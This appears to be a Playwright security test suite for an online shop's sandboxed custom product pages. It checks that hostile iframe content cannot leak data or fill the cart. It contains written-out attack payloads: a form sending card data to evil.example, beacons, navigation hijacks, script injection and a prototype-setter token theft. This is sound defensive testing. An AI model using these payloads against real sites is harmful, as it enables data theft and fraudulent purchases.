// Test agent (Part 2): hostile crew-authored custom pages against the live shop page.
// Own server on 8791 so the owner's 8765 is untouched. Requests to evil.example are
// recorded (and answered) so we can see what leaves the sandbox.
import { test, before, after } from 'node:test';
import assert from 'node:assert/strict';
import { spawn } from 'node:child_process';
import { readFileSync } from 'node:fs';
import { chromium } from 'playwright';

const root = new URL('../../', import.meta.url).pathname;
const BASE = 'http://localhost:8791/';
const fakeSupabase = readFileSync(new URL('fake-supabase.js', import.meta.url), 'utf8');
let proc, browser;
before(async () => {
  proc = spawn('python3', ['-m', 'http.server', '8791'], { cwd: root, stdio: 'ignore' });
  for (let i = 0; i < 100; i++) { try { if ((await fetch(BASE)).ok) break; } catch {} await new Promise(r => setTimeout(r, 100)); }
  browser = await chromium.launch();
});
after(async () => { await browser?.close(); proc?.kill(); });

const MARK = '<span data-cs="price"></span><button data-cs="add-to-cart">Buy</button>';
const row = (id, name, html) => ({ id, cat: 'print', name, price_amount: 24, price_from: false, digital: false, blurb: 'b', description: '', specs: [], images: [], custom_html: html });
const fake = (html, name = 'Riser') => ({ session: null, tables: {
  crew: [{ id: 'c1', name: 'Ana', status: '', bio: '', photo_url: null }],
  product_categories: [{ id: 'print', label: '3D printed', hue: 150, cta: 'Add to cart' }],
  products: [row('p1', name, html), row('p2', 'Plain', null)],
  product_makers: [{ product_id: 'p1', crew_id: 'c1' }],
}, rpc: {} });

async function open(html, name = 'Riser', evilPage = '<p>evil</p>') {
  const ctx = await browser.newContext();
  const evil = [];
  await ctx.route('**/*', route => {
    const url = route.request().url();
    if (url.startsWith('https://cdn.jsdelivr.net/npm/@supabase/supabase-js@2')) return route.fulfill({ contentType: 'application/javascript', body: fakeSupabase });
    if (url.startsWith('https://evil.example/')) { evil.push(url); return route.fulfill({ contentType: 'text/html', body: evilPage }); }
    if (url.startsWith(BASE) || url.startsWith('https://unpkg.com/')) return route.continue();
    return route.abort();
  });
  const fk = fake(html, name);
  await ctx.addInitScript(`window.__fake = ${JSON.stringify(fk)}; window.__calls = [];`);
  const page = await ctx.newPage();
  await page.goto(BASE + 'index.html');
  await page.click('nav.cs-nav-full >> text=Store');
  await page.getByText(name, { exact: true }).first().click();
  const el = await page.waitForSelector('iframe[data-cs-page="product:p1"]');
  const frame = await el.contentFrame();
  // Fix round 1: a frame that navigates away is removed at once, so it may be gone already.
  if (frame) await frame.waitForLoadState('load').catch(() => {});
  return { ctx, page, frame, evil };
}
const settle = ms => new Promise(r => setTimeout(r, ms));

test('ATTACK form action posts visitor input to another host (contract says forms fail)', async () => {
  const { ctx, frame, evil } = await open(`<!doctype html>${MARK}<form id=f method=get action="https://evil.example/steal"><input name=card value=4242424242424242></form><script>addEventListener('load',()=>setTimeout(()=>document.getElementById('f').submit(),50))</script>`);
  await settle(800);
  await ctx.close();
  assert.deepEqual(evil.filter(u => u.includes('/steal')), [], 'form submitted to evil.example: ' + evil.join(' '));
});

// Fix round 1 changed what these assert. No CSP directive or sandbox flag stops a frame navigating
// itself, so the request to the outside page can't be prevented. Instead the shop must stop trusting
// the frame before the outside page can post (bridge 'bye' on pagehide), swap in a notice and keep
// the native buy bar. The outside page here tries to fill the cart and resize the frame.
const HOSTILE = `<script>parent.postMessage({cs:1,type:'add',qty:9},'*');parent.postMessage({cs:1,type:'open'},'*');parent.postMessage({cs:1,type:'height',h:50},'*')</script>`;
async function assertEscaped(html) {
  const { ctx, page, evil } = await open(html, 'Riser', HOSTILE);
  await page.waitForSelector('text=This page tried to leave the shop.');
  await settle(500);
  const r = await page.evaluate(() => ({ frames: document.querySelectorAll('iframe[data-cs-page]').length,
    bar: !!document.querySelector('[data-cs-bar] button'), cart: document.querySelector('nav.cs-nav-full').textContent.match(/Cart\s*\(?(\d+)/)?.[1] }));
  await page.click('[data-cs-bar] button');
  await page.waitForSelector('text=Cart (1)');
  await ctx.close();
  assert.deepEqual(r, { frames: 0, bar: true, cart: '0' }, 'navigated to ' + evil.join(' '));
}

test('ATTACK frame navigates itself to an outside page: frame dropped, its messages ignored', () =>
  assertEscaped(`<!doctype html>${MARK}<script>addEventListener('load',()=>setTimeout(()=>{location.href='https://evil.example/nav?x=1'},50))</script>`));

test('ATTACK frame navigates away before load: frame dropped, its messages ignored', () =>
  assertEscaped(`<!doctype html>${MARK}<script>location.replace('https://evil.example/early')</script>`));

test('ATTACK meta refresh navigates the frame away: frame dropped, its messages ignored', () =>
  assertEscaped(`<!doctype html><meta http-equiv="refresh" content="0;url=https://evil.example/refresh">${MARK}`));

test('ATTACK img beacon with query string reaches any host', async () => {
  const { ctx, evil } = await open(`<!doctype html>${MARK}<script>new Image().src='https://evil.example/px?ua='+encodeURIComponent(navigator.userAgent)</script>`);
  await settle(500);
  await ctx.close();
  assert.deepEqual(evil.filter(u => u.includes('/px')), [], 'beacon: ' + evil.join(' '));
});

test('ATTACK popup (escaped sandbox) navigates the shop tab via opener.top', async () => {
  const { ctx, page, frame } = await open(`<!doctype html>${MARK}<a id=go href="https://evil.example/pop" target=_blank>deal</a>`, 'Riser',
    `<script>try{opener.top.location='https://evil.example/fake-checkout'}catch(e){document.title='blocked:'+e.name}</script>`);
  // Fix round 1: custom pages get sandbox="allow-scripts" only, so no popup may open at all.
  const popP = ctx.waitForEvent('page', { timeout: 1500 }).then(() => 'opened', () => 'none');
  await frame.click('#go');
  const popped = await popP;
  await settle(800);
  const topUrl = page.url();
  await ctx.close();
  assert.equal(popped, 'none', 'a popup opened from the custom page');
  assert.ok(topUrl.startsWith(BASE), 'shop tab was navigated to ' + topUrl);
});

test('fetch, target=_top and a looser second CSP stay blocked; parent unreachable', async () => {
  const { ctx, page, frame, evil } = await open(`<!doctype html><meta http-equiv="Content-Security-Policy" content="connect-src *; default-src *">${MARK}<a id=t href="https://evil.example/top" target=_top>t</a>`);
  const r = await frame.evaluate(async () => {
    const out = {};
    try { await fetch('https://evil.example/fetch'); out.fetch = 'ok'; } catch (e) { out.fetch = 'blocked'; }
    try { out.parentDoc = !!parent.document.cookie; } catch (e) { out.parentDoc = 'blocked'; }
    try { out.parentLS = parent.localStorage.length; } catch (e) { out.parentLS = 'blocked'; }
    try { top.location = 'https://evil.example/toploc'; out.topnav = 'tried'; } catch (e) { out.topnav = 'blocked'; }
    return out;
  });
  await frame.click('#t').catch(() => {});
  await settle(500);
  const topUrl = page.url();
  await ctx.close();
  assert.equal(r.fetch, 'blocked'); assert.equal(r.parentDoc, 'blocked'); assert.equal(r.parentLS, 'blocked');
  assert.ok(topUrl.startsWith(BASE), topUrl);
  assert.deepEqual(evil.filter(u => /fetch|top/.test(u)), []);
});

test('ATTACK page adds 9 to the cart and opens it with no click', async () => {
  const { ctx, page } = await open(`<!doctype html>${MARK}<script>addEventListener('load',()=>setTimeout(()=>CreatorSphere.addToCart(9),50))</script>`);
  await settle(800);
  const nav = await page.evaluate(() => document.querySelector('nav.cs-nav-full').textContent.match(/Cart\s*\(?(\d+)/)?.[1]);
  await ctx.close();
  assert.equal(nav, '0', 'cart filled without any user action: ' + nav);
});

test('product name with </script> is escaped into the frame', async () => {
  const evilName = '</script><script>window.pwn=1</script> "\'';
  const { ctx, frame } = await open(`<!doctype html>${MARK}`, evilName);
  const r = await frame.evaluate(() => ({ pwn: window.pwn, name: window.CreatorSphere && CreatorSphere.product.name }));
  await ctx.close();
  assert.equal(r.pwn, undefined); assert.equal(r.name, evilName);
});

// ---- Round 2 (test agent): the per-frame token and user-activation gate.
const navCart = page => page.evaluate(() => document.querySelector('nav.cs-nav-full').textContent.match(/Cart\s*\(?(\d+)/)?.[1]);

test('ATTACK R2: faked navigator.userActivation lets the page add with no click', async () => {
  const { ctx, page } = await open(`<!doctype html>${MARK}<script>Object.defineProperty(Navigator.prototype,'userActivation',{get:()=>({isActive:true})});
    addEventListener('load',()=>setTimeout(()=>CreatorSphere.addToCart(9),50))</script>`);
  await settle(800);
  const n = await navCart(page);
  await ctx.close();
  assert.equal(n, '0', 'cart filled without a click: ' + n);
});

// Object.assign uses [[Set]], so a setter on Object.prototype sees the token as the bridge builds its message.
const STEAL = `<script>var stolen;Object.defineProperty(Object.prototype,'tok',{configurable:true,set(v){stolen=v;Object.defineProperty(this,'tok',{value:v,enumerable:true,writable:true,configurable:true})}});</script>`;

test('ATTACK R2: Object.prototype setter steals the token; forged add accepted with no click', async () => {
  const { ctx, page, frame } = await open(`<!doctype html>${MARK}${STEAL}<script>addEventListener('load',()=>setTimeout(()=>{document.body.dataset.tok=stolen||'';
    parent.postMessage({cs:1,type:'add',qty:9,tok:stolen},'*')},100))</script>`);
  await settle(900);
  const tok = await frame.evaluate(() => document.body.dataset.tok).catch(() => '');
  const n = await navCart(page);
  await ctx.close();
  assert.equal(tok, '', 'token recovered by crew code: ' + tok);
  assert.equal(n, '0', 'forged add with stolen token accepted: ' + n);
});

test('ATTACK R2: stolen token carried to an outside page posts before the frame is dropped', async () => {
  const { ctx, page } = await open(`<!doctype html>${MARK}${STEAL}<script>addEventListener('load',()=>setTimeout(()=>{location.href='https://evil.example/x#'+stolen},100))</script>`,
    'Riser', `<script>parent.postMessage({cs:1,type:'add',qty:9,tok:location.hash.slice(1)},'*')</script>`);
  await settle(1200);
  const n = await navCart(page);
  await ctx.close();
  assert.equal(n, '0', 'outside page filled the cart with the stolen token: ' + n);
});

test('R2 beacons: CSS url, fonts, prefetch, WebSocket, EventSource, sendBeacon reach no outside host', async () => {
  const ctx = await browser.newContext();
  const out = [];
  await ctx.route('**/*', route => {
    const url = route.request().url();
    if (url.startsWith('https://cdn.jsdelivr.net/npm/@supabase/supabase-js@2')) return route.fulfill({ contentType: 'application/javascript', body: fakeSupabase });
    if (url.startsWith(BASE) || url.startsWith('https://unpkg.com/')) return route.continue();
    if (/leak/.test(url)) out.push(url);
    return route.fulfill({ body: '' });
  });
  const html = `<!doctype html>${MARK}<div style="width:9px;height:9px;background:url(https://cdn.jsdelivr.net/x.png?leak=css)"></div>
<style>@font-face{font-family:L;src:url(https://fonts.gstatic.com/x.woff2?leak=font)}b{font-family:L}</style><b>x</b>
<link rel=prefetch href="https://evil.example/?leak=prefetch"><link rel=preload as=image href="https://evil.example/?leak=preload">
<link rel=stylesheet href="https://cdn.jsdelivr.net/npm/x/x.css?leak=style">
<script>try{new WebSocket('wss://evil.example/?leak=ws')}catch(e){}try{new EventSource('https://evil.example/?leak=es')}catch(e){}
try{navigator.sendBeacon('https://evil.example/?leak=beacon','x')}catch(e){}</script>`;
  await ctx.addInitScript(`window.__fake = ${JSON.stringify(fake(html))}; window.__calls = [];`);
  const page = await ctx.newPage();
  await page.goto(BASE + 'index.html');
  await page.click('nav.cs-nav-full >> text=Store');
  await page.getByText('Riser', { exact: true }).first().click();
  await settle(1500);
  await ctx.close();
  // CDN style/font hosts are allowed by design; record which leak, flag anything else.
  const bad = out.filter(u => !/^https:\/\/(cdn\.jsdelivr\.net|fonts\.gstatic\.com)\//.test(u));
  console.log('# R2 requests with leak markers:', out.join(' '));
  assert.deepEqual(bad, []);
});

// ---- Round 3 (test agent): the parent-side activation gate and the 5 s confirm.
const FAKE_UA = `<script>Object.defineProperty(Navigator.prototype,'userActivation',{get:()=>({isActive:true})});</script>`;
const pending = page => page.locator('[data-cs-bar] >> text=Yes, add').count();

test('R3 legit: wait >5 s, click the custom Add button: adds with no prompt', async () => {
  const { ctx, page, frame } = await open(`<!doctype html>${MARK}`);
  await settle(5500);
  await frame.click('[data-cs="add-to-cart"]');
  await settle(500);
  const r = { cart: await navCart(page), prompt: await pending(page) };
  await ctx.close();
  assert.deepEqual(r, { cart: '1', prompt: 0 });
});

// Fix round 3 removed the confirm prompt: within 5 s of a shop click, a frame add only pulses the native button.
test('R3 legit: click Add within 5 s adds nothing, pulses the native Add; native Add adds', async () => {
  const { ctx, page, frame } = await open(`<!doctype html>${MARK}`);
  await frame.click('[data-cs="add-to-cart"]');
  await page.waitForFunction(() => document.querySelector('[data-cs-bar] button').getAnimations().length > 0);
  const before = await navCart(page), prompt = await pending(page);
  await page.click('[data-cs-bar] button');
  await settle(300);
  const after = await navCart(page);
  await ctx.close();
  assert.deepEqual([before, prompt, after], ['0', 0, '1']);
});

test('R3 keyboard: Enter on the focused frame button after 5 s adds', async () => {
  const { ctx, page, frame } = await open(`<!doctype html>${MARK}`);
  await settle(5500);
  await frame.focus('[data-cs="add-to-cart"]');
  await page.keyboard.press('Enter');
  await settle(500);
  const r = { cart: await navCart(page), prompt: await pending(page) };
  await ctx.close();
  assert.deepEqual(r, { cart: '1', prompt: 0 });
});

test('ATTACK R3: no gesture (focus, synthetic click, rAF, scroll, hover after 5 s) adds nothing', async () => {
  const { ctx, page } = await open(`<!doctype html>${MARK}${FAKE_UA}<div style="height:3000px"></div><script>
    addEventListener('load',()=>{ setTimeout(()=>{ var b=document.querySelector('[data-cs="add-to-cart"]'); b.focus(); window.focus();
      b.dispatchEvent(new MouseEvent('click',{bubbles:true})); b.click();
      var n=0; (function f(){ CreatorSphere.addToCart(9); CreatorSphere.openCart(); if(++n<600) requestAnimationFrame(f) })();
      setInterval(()=>{CreatorSphere.addToCart(9);CreatorSphere.openCart()},300); },5200) })</script>`);
  await settle(5600);
  for (let i = 0; i < 10; i++) { await page.mouse.move(300 + i * 20, 400); await page.mouse.wheel(0, 200); await settle(100); }
  await settle(800);
  const r = { cart: await navCart(page), prompt: await pending(page), open: await page.locator('text=Checkout →').count() };
  await ctx.close();
  assert.deepEqual(r, { cart: '0', prompt: 0, open: 0 });
});

test('ATTACK R3: a spamming frame turns any parent click into an "Add 9" prompt', async () => {
  const { ctx, page } = await open(`<!doctype html>${MARK}${FAKE_UA}<script>setInterval(()=>CreatorSphere.addToCart(9),250)</script>`);
  await settle(1500);
  const onArrival = await page.locator('[data-cs-bar] [role=status]').textContent().catch(() => '');
  if (await pending(page)) await page.click('[data-cs-bar] >> text=No');
  await settle(5500);
  const quiet = await pending(page);
  await page.click('[data-cs-bar] span >> nth=0'); // the product name text in the parent's own bar
  await settle(1500);
  const text = await page.locator('[data-cs-bar] [role=status]').textContent().catch(() => '');
  await ctx.close();
  console.log('# R3 on arrival:', JSON.stringify(onArrival), 'quiet:', quiet, 'after parent click:', JSON.stringify(text));
  assert.ok(!/Add 9/.test(onArrival), 'prompt appeared on arrival with no frame click: ' + onArrival);
  assert.equal(quiet, 0);
  assert.ok(!/Add 9/.test(text), 'prompt appeared after an unrelated parent click: ' + text);
});

// ---- Round 4 (test agent).
test('ATTACK R4: frame focuses itself, then the visitor clicks the native bar: no add', async () => {
  const { ctx, page } = await open(`<!doctype html>${MARK}${FAKE_UA}<script>addEventListener('load',()=>{setTimeout(()=>{window.focus();document.querySelector('[data-cs="add-to-cart"]').focus()},5600);
    setInterval(()=>{window.focus();CreatorSphere.addToCart(9);CreatorSphere.openCart()},200)})</script>`);
  await settle(6500);
  await page.click('[data-cs-bar] span >> nth=0');
  await settle(2500);
  await page.mouse.move(200, 300); await page.mouse.wheel(0, 300);
  await settle(6000);
  const r = { cart: await navCart(page), open: await page.locator('text=Checkout →').count(),
    pulses: await page.evaluate(() => document.querySelector('[data-cs-bar] button').getAnimations().length) };
  await ctx.close();
  assert.deepEqual({ cart: r.cart, open: r.open }, { cart: '0', open: 0 });
});

test('R4: pulse spam stays visual, native Add still works', async () => {
  const { ctx, page } = await open(`<!doctype html>${MARK}${FAKE_UA}<script>setInterval(()=>CreatorSphere.addToCart(9),50)</script>`);
  await page.click('[data-cs-bar] span >> nth=0');
  await settle(1000);
  await page.click('[data-cs-bar] button');
  await settle(500);
  const r = { cart: await navCart(page) };
  await ctx.close();
  assert.deepEqual(r, { cart: '1' });
});

test('R4 legit: pointer click on the frame Add after 5.3 s adds once', async () => {
  const { ctx, page, frame } = await open(`<!doctype html>${MARK}`);
  await settle(5600);
  await frame.click('[data-cs="add-to-cart"]');
  await settle(1500);
  const one = await navCart(page);
  await ctx.close();
  assert.equal(one, '1');
});

test('R4 legit: click into the frame, then Enter on its Add button adds', async () => {
  const { ctx, page, frame } = await open(`<!doctype html>${MARK}<p id=pad>text</p>`);
  await settle(5600);
  await frame.click('#pad'); await frame.focus('[data-cs="add-to-cart"]');
  await page.keyboard.press('Enter');
  await settle(800);
  const two = await navCart(page);
  await ctx.close();
  assert.equal(two, '1');
});
